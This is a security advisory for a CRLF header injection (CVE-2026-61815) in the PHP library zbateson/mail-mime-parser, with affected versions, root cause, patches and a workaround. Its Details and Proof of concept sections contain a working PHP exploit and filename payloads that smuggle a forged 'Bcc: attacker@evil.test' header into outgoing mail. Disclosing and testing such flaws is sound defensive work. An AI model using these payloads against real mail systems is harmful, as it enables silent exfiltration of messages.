---
id: "ghsa-36h5-qg4p-q2qf"
title: "GHSA-36h5-qg4p-q2qf: zbateson/mail-mime-parser has CRLF header injection via attachment filename"
aliases:
  - "GHSA-36h5-qg4p-q2qf"
  - "CVE-2026-61815"
order: 79739075
ghsa:
  id: "GHSA-36h5-qg4p-q2qf"
  severity: "HIGH"
  published: "2026-09-24T19:46:32Z"
  modified: "2026-09-24T19:46:32Z"
  ecosystems:
    - "Packagist"
  packages:
    - "zbateson/mail-mime-parser"
  cwes:
    - "CWE-93"
---

# GHSA-36h5-qg4p-q2qf: zbateson/mail-mime-parser has CRLF header injection via attachment filename

| Field | Value |
| --- | --- |
| Advisory | GHSA-36h5-qg4p-q2qf |
| Aliases | CVE-2026-61815 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N` |
| Weaknesses | [CWE-93](https://cwe.mitre.org/data/definitions/93.html) |
| Published | 2026-09-24T19:46:32Z |
| Modified | 2026-09-24T19:46:32Z |
| Reviewed by GitHub | 2026-09-24T19:46:32Z |
| Published by NVD | 2026-09-24T18:17:17Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | zbateson/mail-mime-parser | introduced 0, fixed 3.0.6 |  |
| Packagist | zbateson/mail-mime-parser | introduced 4.0.0, fixed 4.0.2 |  |

## Details

##### Impact

A CRLF (carriage-return / line-feed) header injection  affecting any application that uses this library to build or forward MIME messages with an attacker-influenced attachment filename.
  
Attachment filenames are interpolated into the `Content-Type` and `Content-Disposition` header values without stripping CR/LF, so a filename containing `\r\n` serializes as one or more additional, attacker-controlled header lines (for example a forged `Bcc:` that silently exfiltrates a copy of the outgoing message). The untrusted filename can come directly from parsed inbound mail, so no local construction is required — an application that re-attaches or re-sends a parsed filename is exposed.

##### Details

On the outbound side, `MultipartHelper::createAndAddPartForAttachment()` sanitizes the filename only with `iconv('UTF-8','US-ASCII//translit//ignore', $filename)`. CR and LF are valid US-ASCII, so they survive that filter, and the value is then written into the header verbatim via `MimePart::setRawHeader()`. A filename of `doc\r\nBcc: attacker@evil.test` therefore serializes as:

```
Content-Disposition: attachment;
 filename="doc
Bcc: attacker@evil.test"
```

The `filename` value closes after `doc`, and `Bcc: attacker@evil.test` stands as its own header line.

The decode side is affected as well, which is what makes purely inbound exploitation possible:

- `ParameterPart::decodePartValue()` `rawurldecode()`s an RFC 2231 `filename*=` parameter with no control-character stripping, so
  a crafted `filename*=utf-8''doc%0D%0ABcc:...` makes `getFilename()` return a string with embedded `\r\n`.
- The RFC 2047 path (`MimeToken`) strips `\r`/`\n` from the *encoded* word, but then base64/quoted-printable-decodes it, which
  can reintroduce CR/LF into the decoded value.

As a result `getFilename()` can already hand back a value containing newlines for crafted inbound mail, which then flows into outbound headers when that filename is reused.

##### Proof of concept

```php
composer require zbateson/mail-mime-parser

<?php
require 'vendor/autoload.php';
use ZBateson\MailMimeParser\MailMimeParser;
use ZBateson\MailMimeParser\Message;

$parser = new MailMimeParser();

function attachAndReport(string $filename): void {
    $out = Message::from("From: me@host\r\nContent-Type: text/plain\r\n\r\nhi\r\n", false);
    $out->addAttachmentPart('payload', 'application/octet-stream', $filename);
    echo (strpos($out->__toString(), "\r\nBcc: attacker@evil.test") !== false)
        ? "INJECTED\n" : "clean\n";
}

attachAndReport('invoice.pdf');                    // => clean
attachAndReport("doc\r\nBcc: attacker@evil.test"); // => INJECTED

// The CRLF reaches getFilename() straight from parsed mail via an
// RFC 2231 filename*= parameter, so no local construction is needed:
$inbound = "Content-Type: multipart/mixed; boundary=b\r\n\r\n"
    . "--b\r\nContent-Type: application/octet-stream\r\n"
    . "Content-Disposition: attachment; filename*=utf-8''doc%0D%0ABcc:%20attacker@evil.test\r\n\r\n"
    . base64_encode('data') . "\r\n--b--\r\n";
$fn = $parser->parse($inbound, false)->getAllAttachmentParts()[0]->getFilename();
var_dump($fn);        // => string(28) "doc\r\nBcc: attacker@evil.test"
attachAndReport($fn); // => INJECTED
```

##### Patches

Fixed in 4.0.2 and 3.0.6. Users should upgrade to one of these (or later) versions.

Versions 1.x and 2.x are also affected but are end-of-life and will not receive patches; users on those lines should upgrade to a fixed release.

##### Workarounds

If upgrading is not immediately possible, strip CR and LF from any filename before passing it to attachment APIs, and from the result of getFilename() before reusing it in a constructed message — e.g. preg_replace('/[\r\n]+/', ' ', $filename).

- Found and reported privately by Ilia Alshanetsky (@iliaal), who also proposed fixes that informed the patches.

## References

- WEB: <https://github.com/zbateson/mail-mime-parser/security/advisories/GHSA-36h5-qg4p-q2qf>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-61815>
- WEB: <https://github.com/zbateson/mail-mime-parser/commit/81859c06abb5d79f04b7a3254d293d0a91065948>
- WEB: <https://github.com/zbateson/mail-mime-parser/commit/d2970b5df266f62e5ee8e675bfb05502b70fc6e1>
- PACKAGE: <https://github.com/zbateson/mail-mime-parser>
- WEB: <https://github.com/zbateson/mail-mime-parser/releases/tag/3.0.7>
- WEB: <https://github.com/zbateson/mail-mime-parser/releases/tag/4.0.2>
